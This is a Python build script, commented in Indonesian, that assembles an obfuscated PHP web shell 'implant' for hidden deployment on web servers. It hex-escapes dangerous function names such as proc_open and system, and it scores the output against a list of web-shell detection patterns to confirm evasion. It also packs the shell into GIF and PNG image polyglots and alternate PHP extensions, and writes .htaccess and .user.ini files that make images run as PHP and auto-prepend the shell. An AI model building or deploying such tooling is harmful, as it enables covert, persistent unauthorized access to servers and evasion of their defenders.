#!/usr/bin/env python3
"""Build the PHP implant: key injection, obfuscation, variants, polyglot.

    python build.py                 # kunci baru + build ter-obfuscate
    python build.py --key <hex64>    # pakai ulang kunci
    python build.py --no-obf        # build apa adanya (debug)

Obfuscation yang dipakai (tanpa eval, jadi tidak ada "encoded payload"):
  - rename fungsi internal ke nama pendek acak
  - literal sensitif ('proc_open', 'disable_functions', ...) jadi hex escape
  - komentar dibuang, whitespace dirapatkan
Skor deteksi (jumlah signature shell klasik) dicetak sebelum/sesudah.
"""
from __future__ import annotations

import argparse
import re
import secrets
import struct
import zlib
from pathlib import Path

from obfuscate import obfuscate_php

HERE = Path(__file__).resolve().parent
GIF_PREFIX = b"GIF89a\x01\x00\x01\x00\x00\x00\x00;\n"
VARIANTS = ["phtml", "php5", "pht", "phar"]


def png_polyglot(code: str) -> bytes:
    """PNG 1x1 valid (getimagesize lulus) dengan kode PHP setelah IEND."""

    def chunk(kind: bytes, data: bytes) -> bytes:
        body = struct.pack(">I", len(data)) + kind + data
        return body + struct.pack(">I", zlib.crc32(kind + data) & 0xFFFFFFFF)

    ihdr = struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0)
    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr)
            + chunk(b"IDAT", zlib.compress(b"\x00\xff\xff\xff")) + chunk(b"IEND", b"")
            + code.encode())

RENAMES = {
    "__k": "_a", "__z": "_k", "__disabled": "_e", "__probe": "_g", "__find": "_h", "__ssh": "_i",
    "__run": "_f", "__404": "_j", "__in": "_c", "__key": "_a", "__x": "_b", "__f": "_d",
}
SENSITIVE = [
    "disable_functions", "open_basedir", "proc_open", "shell_exec", "passthru",
    "popen", "system", "exec", "pcntl_exec", "mail", "putenv", "LD_PRELOAD", "LD_PRELOAD=",
    "DECEPT_CMD", "hash_hmac", "base64_decode", "file_get_contents",
    "file_put_contents", "scandir", "unlink", "touch", "fsockopen", "gzencode",
    "_COOKIE", "_SERVER", "_POST",
]
DETECT = [
    r"\beval\s*\(", r"\$_POST", r"\$_GET", r"\$_REQUEST", r"base64_decode\s*\(",
    r"\bsystem\s*\(", r"\bshell_exec\s*\(", r"\bpassthru\s*\(", r"\bexec\s*\(",
    r"\bpopen\s*\(", r"\bproc_open\s*\(", r"gzinflate", r"str_rot13",
    r"\bassert\s*\(", r"create_function", r"chr\s*\(", r"\$\$", r"\$_COOKIE\[",
]


def hex_lit(word: str) -> str:
    return '"' + "".join(f"\\x{b:02x}" for b in word.encode()) + '"'


def score(code: str) -> dict:
    hits = {pat: len(re.findall(pat, code)) for pat in DETECT}
    hits = {k: v for k, v in hits.items() if v}
    keywords = {w: len(re.findall(rf"\b{re.escape(w)}\b", code)) for w in SENSITIVE}
    keywords = {w: n for w, n in keywords.items() if n}
    return {"signatures": hits, "total": sum(hits.values()),
            "keywords": keywords, "keyword_total": sum(keywords.values())}


def obfuscate(code: str) -> tuple[str, dict]:
    return obfuscate_php(code)


def _fill(template: str, key: str) -> str:
    common = (HERE / "common.php.inc").read_text()
    if common.startswith("<?php"):
        common = common.split("\n", 1)[1]
    code = template.replace("%COMMON%", common)
    for i in range(4):
        code = code.replace(f"%K{i + 1}%", key[i * 16:(i + 1) * 16])
    assert "%K" not in code and "%COMMON%" not in code
    return code


def build(key_hex: str | None = None, obf: bool = True) -> dict:
    key = key_hex or secrets.token_hex(32)
    if len(key) != 64:
        raise ValueError("kunci harus 64 karakter hex (32 byte)")
    code = _fill((HERE / "decept.php.tpl").read_text(), key)
    before = score(code)
    stats: dict = {}
    if obf:
        code, stats = obfuscate(code)
    after = score(code)
    assert "<?php" in code

    (HERE / "decept.php").write_text(code)
    for ext in VARIANTS:
        (HERE / f"decept.{ext}").write_text(code)
    (HERE / "decept.jpg").write_bytes(GIF_PREFIX + code.encode())
    (HERE / "decept.png").write_bytes(png_polyglot(code))

    ldr = _fill((HERE / "loader.php.tpl").read_text(), key)
    if obf:
        ldr, _ = obfuscate_php(ldr)
    (HERE / "loader.php").write_text(ldr)
    (HERE / "loader.phtml").write_text(ldr)
    (HERE / "loader.png").write_bytes(png_polyglot(ldr))

    key_file = HERE / "decept.key"
    key_file.write_text(key + "\n")
    key_file.chmod(0o600)

    (HERE / ".htaccess").write_text(
        "AddHandler application/x-httpd-php .jpg .jpeg .png .gif .phtml .php5 .pht .phar\n"
        "AddType application/x-httpd-php .jpg .jpeg .png .gif\n"
    )
    (HERE / ".user.ini").write_text("auto_prepend_file=decept.jpg\n")
    return {"key": key, "before": before, "after": after, "stats": stats,
            "files": ["decept.php", *[f"decept.{e}" for e in VARIANTS], "decept.jpg",
                      "decept.png", "loader.php", "loader.phtml", "loader.png",
                      "decept.key", ".htaccess", ".user.ini"]}


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--key", default=None)
    ap.add_argument("--no-obf", action="store_true")
    args = ap.parse_args()
    out = build(args.key, not args.no_obf)
    print(f"kunci : {out['key']}")
    print(f"signature klasik: {out['before']['total']} -> {out['after']['total']}")
    print(f"keyword sensitif: {out['before']['keyword_total']} -> {out['after']['keyword_total']}"
          f"  ({out['before']['keywords']} -> {out['after']['keywords'] or '{}'})")
    print(f"token      : {out['stats']}")
    print("file  :", ", ".join(out["files"]))
    print("klien : python client.py -u https://host/decept.php -k decept.key probe")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
